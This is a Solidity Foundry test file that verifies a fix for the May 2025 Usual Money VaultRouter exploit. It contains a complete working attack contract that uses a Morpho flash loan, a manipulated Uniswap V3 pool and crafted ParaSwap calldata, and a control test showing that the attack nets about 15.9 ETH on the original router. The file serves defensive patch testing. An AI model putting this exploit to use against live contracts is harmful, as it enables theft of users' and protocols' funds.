// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Usual Money VaultRouter exploit (May 2025).
//
// The fix (patch/fix.diff): for a USD0++ deposit, VaultRouter.deposit() computes its own
// minimum sUSDS output from sUSDS's exchange rate (previewDeposit, minus 0.5%) and uses it
// whenever it is higher than the caller's minTokensToReceive. This is the floor Usual
// shipped in the redeployed router 0x4f6e3115d607a10a68c9ab35102016cc92b178fd. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-05-UsualMoney_exp --match-path test/UsualMoney_patch.sol -vv

interface IERC20P {
    function approve(address spender, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

interface IWETHP is IERC20P {
    function withdraw(uint256 wad) external;
}

interface IsUSDS is IERC20P {
    function previewDeposit(uint256 assets) external view returns (uint256);
}

interface IUsd0PP is IERC20P {
    function getRemainingUnwrapAllowance(address user) external view returns (uint256);
}

interface ICurvePoolP {
    function exchange(int128 i, int128 j, uint256 dx, uint256 min_dy, address receiver) external returns (uint256);
}

interface INPM {
    struct MintParams {
        address token0;
        address token1;
        uint24 fee;
        int24 tickLower;
        int24 tickUpper;
        uint256 amount0Desired;
        uint256 amount1Desired;
        uint256 amount0Min;
        uint256 amount1Min;
        address recipient;
        uint256 deadline;
    }

    struct DecreaseLiquidityParams {
        uint256 tokenId;
        uint128 liquidity;
        uint256 amount0Min;
        uint256 amount1Min;
        uint256 deadline;
    }

    struct CollectParams {
        uint256 tokenId;
        address recipient;
        uint128 amount0Max;
        uint128 amount1Max;
    }

    function mint(MintParams calldata params)
        external
        payable
        returns (uint256 tokenId, uint128 liquidity, uint256 amount0, uint256 amount1);
    function decreaseLiquidity(DecreaseLiquidityParams calldata params)
        external
        payable
        returns (uint256 amount0, uint256 amount1);
    function collect(CollectParams calldata params) external payable returns (uint256 amount0, uint256 amount1);
    function createAndInitializePoolIfNecessary(address token0, address token1, uint24 fee, uint160 sqrtPriceX96)
        external
        payable
        returns (address pool);
}

interface IMorpho {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface ISwapRouterP {
    struct ExactInputParams {
        bytes path;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
    }

    function exactInput(ExactInputParams calldata params) external payable returns (uint256 amountOut);
}

interface IVaultRouterP {
    function deposit(
        address augustus,
        address tokenIn,
        uint256 amountIn,
        uint256 minTokensToReceive,
        uint256 minSharesToReceive,
        address receiver,
        bytes calldata swapData
    ) external payable returns (uint256 sharesReceived);
}

/// ParaSwap Augustus V5 directUniV3Swap argument (the PoC's swapData decodes to this).
struct UniV3Data {
    address fromToken;
    address toToken;
    address exchange;
    uint256 fromAmount;
    uint256 toAmount;
    uint256 expectedAmount;
    uint256 feePercent;
    uint256 deadline;
    address payable partner;
    bool isApproved;
    address payable beneficiary;
    bytes path;
    bytes permit;
    bytes16 uuid;
}

interface IAugustusDirect {
    function directUniV3Swap(UniV3Data calldata data) external payable;
}

IWETHP constant WETH = IWETHP(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IUsd0PP constant USD0PP = IUsd0PP(0x35D8949372D46B7a3D5A56006AE77B215fc69bC0);
IERC20P constant USDC = IERC20P(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20P constant USD0 = IERC20P(0x73A15FeD60Bf67631dC6cd7Bc5B6e8da8190aCF5);
IsUSDS constant SUSDS = IsUSDS(0xa3931d71877C0E7a3148CB7Eb4463524FEc27fbD);
ICurvePoolP constant CURVE = ICurvePoolP(0x1d08E7adC263CfC70b1BaBe6dC5Bb339c16Eec52);
INPM constant NPM = INPM(0xC36442b4a4522E871399CD717aBDD847Ab11FE88);
address constant UNI_V3_ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
address constant VAULT_ROUTER_ADDR = 0xE033cb1bB400C0983fA60ce62f8eCDF6A16fcE09;
IVaultRouterP constant VAULT_ROUTER = IVaultRouterP(VAULT_ROUTER_ADDR);
IERC20P constant VAULT = IERC20P(0x67ec31a47a4126A66C7bb2fE017308cf5832A4Db); // WrappedDollarVault (usUSDS++)
IMorpho constant MORPHO = IMorpho(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
address constant AUGUSTUS = 0xDEF171Fe48CF0115B1d80b88dc8eAB59176FEe57;

uint256 constant BORROW = 1899838465685386939269479;

/// The DeFiHackLabs attack from test/UsualMoney_exp.sol (run inline on the test contract
/// there), moved into its own contract so it can run against both versions. Calls,
/// amounts and swapData are unchanged; the V3 tokenId and liquidity are taken from the
/// mint instead of hardcoded.
contract UsualAttacker {
    uint256 private tokenId;
    uint128 private liquidity;

    function prep() external {
        SUSDS.approve(address(NPM), 10);
        NPM.createAndInitializePoolIfNecessary(address(USD0), address(SUSDS), 500, 181769597477799861);
        (tokenId, liquidity,,) = NPM.mint(
            INPM.MintParams({
                token0: address(USD0),
                token1: address(SUSDS),
                fee: 500,
                tickLower: -536050,
                tickUpper: -536040,
                amount0Desired: 0,
                amount1Desired: 10,
                amount0Min: 0,
                amount1Min: 0,
                recipient: address(this),
                deadline: 1748370729
            })
        );
    }

    function run() external {
        MORPHO.flashLoan(address(USD0PP), BORROW, bytes(""));
    }

    function onMorphoFlashLoan(uint256, bytes calldata) external {
        USD0PP.approve(VAULT_ROUTER_ADDR, BORROW);
        USD0PP.approve(address(MORPHO), USD0PP.balanceOf(address(this)));

        VAULT_ROUTER.deposit(
            AUGUSTUS,
            address(USD0PP),
            BORROW,
            1,
            0,
            address(this),
            hex"a6886da9000000000000000000000000000000000000000000000000000000000000002000000000000000000000000073a15fed60bf67631dc6cd7bc5b6e8da8190acf5000000000000000000000000a3931d71877c0e7a3148cb7eb4463524fec27fbd000000000000000000000000e592427a0aece92de3edee1f18e0157c0586156400000000000000000000000000000000000000000001924e73188d44bfd301670000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000068360529000000000000000000000000e033cb1bb400c0983fa60ce62f8ecdf6a16fce090000000000000000000000000000000000000000000000000000000000000000000000000000000000000000e033cb1bb400c0983fa60ce62f8ecdf6a16fce0900000000000000000000000000000000000000000000000000000000000001c00000000000000000000000000000000000000000000000000000000000000220d3ba174c721349ff915ec624c071422a00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000002b73a15fed60bf67631dc6cd7bc5b6e8da8190acf50001f4a3931d71877c0e7a3148cb7eb4463524fec27fbd00000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000"
        );

        NPM.decreaseLiquidity(
            INPM.DecreaseLiquidityParams({
                tokenId: tokenId,
                liquidity: liquidity,
                amount0Min: 0,
                amount1Min: 0,
                deadline: 1748370719
            })
        );
        NPM.collect(
            INPM.CollectParams({
                tokenId: tokenId,
                recipient: address(this),
                amount0Max: type(uint128).max,
                amount1Max: type(uint128).max
            })
        );

        USD0.approve(address(CURVE), USD0.balanceOf(address(this)));
        CURVE.exchange(0, 1, USD0.balanceOf(address(this)), 0, address(this));
        USD0PP.approve(address(MORPHO), BORROW);
        USD0PP.approve(address(CURVE), 43847725777335611631336);
        CURVE.exchange(1, 0, 43847725777335611631336, 0, address(this));

        USD0.approve(UNI_V3_ROUTER, USD0.balanceOf(address(this)));
        ISwapRouterP(UNI_V3_ROUTER).exactInput(
            ISwapRouterP.ExactInputParams({
                path: abi.encodePacked(address(USD0), uint24(100), address(USDC), uint24(500), address(WETH)),
                recipient: address(this),
                deadline: 1748370719,
                amountIn: 42973674683230843641696,
                amountOutMinimum: 0
            })
        );
        WETH.withdraw(WETH.balanceOf(address(this)));
    }

    receive() external payable {}
}

contract UsualMoneyPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe033cb1bb400c0983fa60ce62f8ecdf6a16fce09.hex";

    // sUSDS savings-rate state at fork block 22,575,929, which the sparse fork dump never
    // captured and only the patched router reads (via sUSDS.previewDeposit):
    //   slot 5 = rho (uint64, 1748370635) << 192 | chi (uint192), from the last Drip event
    //            before the fork block (block 22,575,923, tx 0x437f78a2...)
    //   slot 6 = ssr, from the last File("ssr") event (block 22,117,224, tx 0xfa915f83...)
    bytes32 constant SUSDS_SLOT5 = 0x00000000683604cb00000000000000000000000003670baca1d4ce75489a34cb;
    bytes32 constant SUSDS_SLOT6 = 0x0000000000000000000000000000000000000000033b2e3cb32f424693241a53;

    address constant USD0_SUSDS_POOL = 0xB4f2210c6641F7D018bd314fECC96f7758be3D68;

    bytes4 constant INSUFFICIENT_AMOUNT_RECEIVED = bytes4(keccak256("InsufficientAmountReceivedAfterSwap()"));

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 22575930 - 1);
        vm.store(address(SUSDS), bytes32(uint256(5)), SUSDS_SLOT5);
        vm.store(address(SUSDS), bytes32(uint256(6)), SUSDS_SLOT6);
        // anvil_state.json holds a placeholder account with code 0x00 at the address of the
        // USD0/sUSDS 0.05% pool the attack creates (the pool did not exist at the fork block;
        // the factory's getPool returns 0). That placeholder makes createPool hit
        // CreateCollision, which is why test/UsualMoney_exp.sol fails on this state. Clear it
        // so the pool can be created as it was on mainnet (the Playground bundle has no code there).
        vm.etch(USD0_SUSDS_POOL, "");
        vm.label(VAULT_ROUTER_ADDR, "VaultRouter");
    }

    function _applyPatch() internal {
        vm.etch(VAULT_ROUTER_ADDR, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _prepAttacker() internal returns (UsualAttacker attacker) {
        attacker = new UsualAttacker{salt: bytes32(uint256(0x5a17))}();
        deal(address(SUSDS), address(attacker), 10);
        attacker.prep();
    }

    /// Control: on the original router the attack nets ~15.93 ETH from zero capital.
    function test_vulnerable_exploitProfits() public {
        UsualAttacker attacker = _prepAttacker();
        uint256 allowanceBefore = USD0PP.getRemainingUnwrapAllowance(VAULT_ROUTER_ADDR);
        attacker.run();
        emit log_named_decimal_uint("vulnerable: attacker ETH", address(attacker).balance, 18);
        emit log_named_decimal_uint(
            "vulnerable: router unwrap allowance used",
            allowanceBefore - USD0PP.getRemainingUnwrapAllowance(VAULT_ROUTER_ADDR),
            18
        );
        assertGt(address(attacker).balance, 15 ether, "vulnerable router should be exploitable");
    }

    /// The patched router: the same deposit reverts at the floor, the whole flash loan
    /// unwinds, the attacker gets nothing and the router's 1:1 unwrap allowance is untouched.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        UsualAttacker attacker = _prepAttacker();
        uint256 allowanceBefore = USD0PP.getRemainingUnwrapAllowance(VAULT_ROUTER_ADDR);
        uint256 floor = SUSDS.previewDeposit(BORROW) - SUSDS.previewDeposit(BORROW) * 5000 / 1_000_000;
        emit log_named_decimal_uint("patched: router floor for the 1,899,838 USD0 swap (sUSDS)", floor, 18);

        vm.expectRevert(INSUFFICIENT_AMOUNT_RECEIVED);
        attacker.run();

        emit log_named_decimal_uint("patched: attacker ETH", address(attacker).balance, 18);
        assertEq(address(attacker).balance, 0, "attacker must not profit");
        assertEq(WETH.balanceOf(address(attacker)), 0, "no WETH either");
        assertEq(
            USD0PP.getRemainingUnwrapAllowance(VAULT_ROUTER_ADDR),
            allowanceBefore,
            "router's 1:1 unwrap allowance is not spent"
        );
        assertEq(VAULT.balanceOf(address(attacker)), 0, "no vault shares minted");
    }

    /// The patch keeps honest USD0++ deposits working: a swap at the market rate clears the
    /// router's floor even when the user passes minTokensToReceive = 1.
    function test_patched_fairUSD0ppDepositStillWorks() public {
        _applyPatch();
        uint256 rate = SUSDS.previewDeposit(1e18); // sUSDS per USD0 (USDS), ~0.947
        emit log_named_decimal_uint("sUSDS per USD0 at the fork block", rate, 18);

        // A fairly priced USD0/sUSDS 0.05% pool (it does not exist at the fork block; the
        // attacker created the same fee tier at a degenerate price). Full-range liquidity.
        address lp = makeAddr("lp");
        deal(address(USD0), lp, 100_000_000e18);
        deal(address(SUSDS), lp, 100_000_000e18 * rate / 1e18);
        uint160 sqrtPriceX96 = uint160(_sqrt(rate * (1 << 96) / 1e18 * (1 << 96)));
        vm.startPrank(lp);
        NPM.createAndInitializePoolIfNecessary(address(USD0), address(SUSDS), 500, sqrtPriceX96);
        USD0.approve(address(NPM), type(uint256).max);
        SUSDS.approve(address(NPM), type(uint256).max);
        NPM.mint(
            INPM.MintParams({
                token0: address(USD0),
                token1: address(SUSDS),
                fee: 500,
                tickLower: -887270,
                tickUpper: 887270,
                amount0Desired: 100_000_000e18,
                amount1Desired: 100_000_000e18 * rate / 1e18,
                amount0Min: 0,
                amount1Min: 0,
                recipient: lp,
                deadline: block.timestamp
            })
        );
        vm.stopPrank();

        // An honest user deposits 10,000 USD0++ through the same ParaSwap directUniV3Swap path.
        address alice = makeAddr("alice");
        uint256 amount = 10_000e18;
        deal(address(USD0PP), alice, amount);
        bytes memory swapData = abi.encodeCall(
            IAugustusDirect.directUniV3Swap,
            (
                UniV3Data({
                    fromToken: address(USD0),
                    toToken: address(SUSDS),
                    exchange: UNI_V3_ROUTER,
                    fromAmount: amount,
                    toAmount: 1,
                    // the quote a front-end passes; Augustus keeps half of any output above it
                    expectedAmount: amount * rate / 1e18 * 9990 / 10_000,
                    feePercent: 0,
                    deadline: block.timestamp,
                    partner: payable(VAULT_ROUTER_ADDR),
                    isApproved: false,
                    beneficiary: payable(VAULT_ROUTER_ADDR),
                    path: abi.encodePacked(address(USD0), uint24(500), address(SUSDS)),
                    permit: "",
                    uuid: bytes16(0)
                })
            )
        );
        uint256 floor = SUSDS.previewDeposit(amount) - SUSDS.previewDeposit(amount) * 5000 / 1_000_000;

        vm.startPrank(alice);
        USD0PP.approve(VAULT_ROUTER_ADDR, amount);
        uint256 shares = VAULT_ROUTER.deposit(AUGUSTUS, address(USD0PP), amount, 1, 0, alice, swapData);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: floor (sUSDS)", floor, 18);
        emit log_named_decimal_uint("patched: alice vault shares", shares, 18);
        assertGt(shares, floor * 99 / 100, "shares reflect a fair swap above the floor");
        assertEq(VAULT.balanceOf(alice), shares, "shares minted to alice");
        assertEq(USD0PP.balanceOf(alice), 0, "USD0++ spent");
    }

    function _sqrt(uint256 x) internal pure returns (uint256 y) {
        if (x == 0) return 0;
        uint256 z = (x + 1) / 2;
        y = x;
        while (z < y) {
            y = z;
            z = (x / z + z) / 2;
        }
    }
}
